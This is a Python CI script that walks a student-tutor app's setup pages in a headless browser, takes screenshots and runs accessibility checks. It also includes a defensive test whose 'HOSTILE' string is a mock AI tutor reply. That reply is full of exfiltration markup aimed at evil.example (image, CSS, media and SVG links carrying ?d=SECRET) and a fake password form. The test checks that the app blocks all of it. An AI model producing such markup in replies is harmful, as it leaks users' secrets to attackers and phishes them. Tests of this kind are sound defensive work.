"""Click through the setup page in a real browser, like a student, saving a screenshot of every step.

    <install dir>/.venv/.../python -X utf8 .github/ci/visual.py <install dir> <screenshot dir>

Uses the stand-in Canvas from e2e.py. The browser is Chrome, Edge (E2E_BROWSER=msedge) or Safari's engine
(E2E_BROWSER=webkit) driven by Playwright. Fails if any page renders without its stylesheet, logs a script error,
has serious or critical accessibility violations (axe-core, WCAG 2 A/AA), or a step doesn't reach its done state.
"""
import base64, hashlib, io, json, os, subprocess, sys, tarfile, time, urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import e2e  # noqa: E402  (stand-in Canvas, ports, helpers)
from playwright.sync_api import sync_playwright  # noqa: E402

SHOTS = Path(sys.argv[2]).resolve()
SHOTS.mkdir(parents=True, exist_ok=True)
CHANNEL = os.environ.get("E2E_BROWSER", "chrome")
problems = []
AXE = ("https://registry.npmjs.org/axe-core/-/axe-core-4.14.1.tgz",
       "sha512-FHfa+lmNjQZfJz1q8wKqIDwC6DExcHt/pkjNQb09a3NPjCKg2rhu5qb2S4r76ASyFNNtuFooJpZe37OgudVGtQ==")


def axe_source():
    """axe-core, pinned by version and checksum, read straight from its npm tarball."""
    data = urllib.request.urlopen(AXE[0], timeout=60).read()
    algo, want = AXE[1].split("-", 1)
    if base64.b64encode(hashlib.new(algo, data).digest()).decode() != want:
        raise SystemExit("axe-core download doesn't match its pinned checksum")
    with tarfile.open(fileobj=io.BytesIO(data), mode="r:gz") as t:
        return t.extractfile("package/axe.min.js").read().decode()


AXE_JS = axe_source()
seen_rules = set()


def accessibility(pg, name):
    pg.add_script_tag(content=AXE_JS)
    res = pg.evaluate("""() => axe.run(document, {runOnly: {type: 'tag', values: ['wcag2a', 'wcag2aa']}})
        .then(r => r.violations.map(v => ({id: v.id, impact: v.impact, help: v.help, n: v.nodes.length,
                                           where: v.nodes.slice(0, 2).map(n => n.target.join(' '))})))""")
    e2e.log(f"axe {name}: " + (", ".join(f"{v['id']}({v['impact']})" for v in res) or "no violations"))
    for v in res:
        if v["impact"] in ("serious", "critical") and (v["id"], name) not in seen_rules:
            seen_rules.add((v["id"], name))
            problems.append(f"{name}: accessibility {v['impact']} {v['id']} ({v['help']}) x{v['n']} at {v['where']}")


def snap(pg, name):
    pg.wait_for_timeout(500)  # let the step's fade-in finish
    pg.screenshot(path=str(SHOTS / f"{name}.png"))
    styled = pg.evaluate("getComputedStyle(document.body).fontFamily")
    if "Public Sans" not in styled and "system-ui" not in styled:
        problems.append(f"{name}: page isn't styled (body font {styled!r})")
    accessibility(pg, name)
    e2e.log(f"shot {name}")


HOSTILE = "\n\n".join([
    "Here is your answer.",
    "![x](https://evil.example/md?d=SECRET)",
    '<img src="https://evil.example/img?d=SECRET"> <img srcset="https://evil.example/srcset?d=SECRET 1x">',
    '<div style="position:fixed;inset:0;z-index:99999;background:url(https://evil.example/css?d=SECRET)">overlay</div>',
    "<style>@import url(https://evil.example/import?d=SECRET); body{background:red}</style>",
    '<form action="https://evil.example/phish" method="post"><input type="password" name="pw"><button>Sign in</button></form>',
    '<video src="https://evil.example/video?d=SECRET"></video><audio src="https://evil.example/audio?d=SECRET"></audio>',
    '```svg\n<svg viewBox="0 0 100 100" xmlns="http://www.w3.org/2000/svg"><image href="https://evil.example/svg?d=SECRET" '
    'width="10" height="10"/><a href="https://example.com"><text y="50">link</text></a></svg>\n```',
    '[a normal link](https://example.com/page)',
])


def hostile_render(pg):
    """A tutor reply carrying every exfiltration and phishing trick the adversarial review found (Dec 2026) must
    render without reaching another host, without forms or styles, and without breaking the rest of the session."""
    sid = "hostile00001"
    (e2e.ROOT / "app" / "sessions").mkdir(parents=True, exist_ok=True)
    (e2e.ROOT / "app" / "sessions" / f"{sid}.json").write_text(json.dumps({
        "id": sid, "course": "phys-7a", "engine": "claude", "model": "opus", "title": "Hostile render check",
        "created": time.time(), "engine_session": None, "messages": [
            {"role": "user", "text": "Question", "ts": time.time()},
            {"role": "tutor", "text": HOSTILE, "ts": time.time()},
            {"role": "user", "text": "After the hostile message", "ts": time.time()}]}))
    outside = []
    pg.on("request", lambda r: outside.append(r.url) if not r.url.startswith((e2e.APP, "data:", "blob:")) else None)
    pg.goto(e2e.APP + f"/#{sid}")
    pg.wait_for_selector("#msgs article.msg", timeout=30000)
    pg.wait_for_timeout(2500)
    pg.wait_for_timeout(500)
    pg.screenshot(path=str(SHOTS / "11-hostile-reply.png"))
    if outside:
        problems.append(f"hostile reply reached other hosts: {outside[:5]}")
    found = pg.evaluate(r"""() => ({forms: document.querySelectorAll('#msgs form, #msgs input, #msgs button.phish').length,
                                   styles: document.querySelectorAll('#msgs style').length,
                                   fixed: [...document.querySelectorAll('#msgs [style]')].filter(e => /fixed/.test(e.getAttribute('style'))).length,
                                   external: [...document.querySelectorAll('#msgs *')].filter(e => e.tagName.toLowerCase() !== 'a' &&
                                       ['src', 'href', 'xlink:href', 'srcset', 'poster'].some(a => /^\s*(https?:)?\/\//i.test(e.getAttribute(a) || ''))).length,
                                   messages: document.querySelectorAll('#msgs article.msg').length,
                                   lastUser: [...document.querySelectorAll('#msgs .msg.user')].pop()?.textContent || ''})""")
    if found["forms"] or found["styles"] or found["fixed"] or found["external"]:
        problems.append(f"hostile reply kept dangerous markup: {found}")
    if found["messages"] != 3 or "After the hostile message" not in found["lastUser"]:
        problems.append(f"the session didn't fully render after the hostile reply: {found}")
    (e2e.ROOT / "app" / "sessions" / f"{sid}.json").unlink()


def main():
    e2e.fake_canvas(e2e.lecture_pdf())
    sys.path.insert(0, str(e2e.ROOT / "tools"))
    import canvas
    signin = subprocess.Popen([canvas.find_chrome(), "--headless=new", f"--remote-debugging-port={e2e.CDP_PORT}",
                               f"--user-data-dir={e2e.TMP / 'browser'}", "--no-first-run", "--no-default-browser-check",
                               e2e.CANVAS + "/"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    env = dict(os.environ, CATCHUP_PORT=str(e2e.APP_PORT), CATCHUP_CDP_PORT=str(e2e.CDP_PORT),
               CATCHUP_CHROME_PROFILE=str(e2e.TMP / "browser"))
    subprocess.run([sys.executable, str(e2e.ROOT / "app/launch.py"), "--no-open"], env=env, check=True, timeout=60)
    try:
        with sync_playwright() as p:
            b = p.webkit.launch() if CHANNEL == "webkit" else p.chromium.launch(channel=CHANNEL)
            # axe is injected as a script, which the app's CSP rightly refuses: the walk's context bypasses CSP for that.
            pg = b.new_context(viewport={"width": 1280, "height": 820}, bypass_csp=True).new_page()
            pg.on("pageerror", lambda e: problems.append(f"script error: {e}"))
            pg.on("console", lambda m: m.type == "error" and problems.append(f"console error: {m.text}"))

            pg.goto(e2e.APP + "/")
            pg.wait_for_url("**/setup**")
            pg.wait_for_selector("section.on")
            snap(pg, "01-welcome")
            pg.click("text=Get started")
            pg.wait_for_selector("#tutor-box .status")
            snap(pg, "02-tutor")
            pg.click("#tutor-next")
            pg.fill("#f-name", "Maya Lopez")
            pg.select_option("#f-pronouns", "she/her")
            pg.fill("#f-school", "State University")
            pg.fill("#f-canvas", e2e.CANVAS)
            pg.fill("#f-about", "Second-year biology major; I like a picture before the equation.")
            snap(pg, "03-about")
            pg.click("#about-form [type=submit]")
            pg.wait_for_selector('section[data-step="time"].on')
            pg.fill("#f-weekday", "2.5")
            pg.fill("#f-weekend", "4")
            snap(pg, "04-time")
            pg.click("#time-form [type=submit]")
            pg.wait_for_selector('section[data-step="canvas"].on')
            pg.wait_for_selector("#canvas-box .status.ok", timeout=90000)
            snap(pg, "05-canvas")
            pg.click("#canvas-next")
            pg.wait_for_selector(".courses input", timeout=120000)
            snap(pg, "06-courses")
            pg.click("#sync-btn")
            pg.wait_for_selector("#sync-box .status.ok", timeout=300000)
            snap(pg, "07-notes-ready")
            pg.click("#sync-box [data-next]")
            pg.wait_for_selector('section[data-step="plans"].on')
            snap(pg, "08-plans")
            pg.goto(e2e.APP + "/setup#done")
            pg.wait_for_selector('section[data-step="done"].on')
            snap(pg, "09-done")
            pg.goto(e2e.APP + "/")
            pg.wait_for_selector(".welcome-course", timeout=30000)
            snap(pg, "10-app")
            hostile = b.new_context(viewport={"width": 1280, "height": 820}).new_page()  # the real CSP applies here
            hostile.on("pageerror", lambda e: problems.append(f"script error: {e}"))
            hostile_render(hostile)
            b.close()
    finally:
        signin.terminate()
    if problems:
        raise SystemExit("visual check found problems:\n  " + "\n  ".join(problems))
    e2e.log(f"VISUAL OK ({CHANNEL}); screenshots in {SHOTS}")


if __name__ == "__main__":
    main()
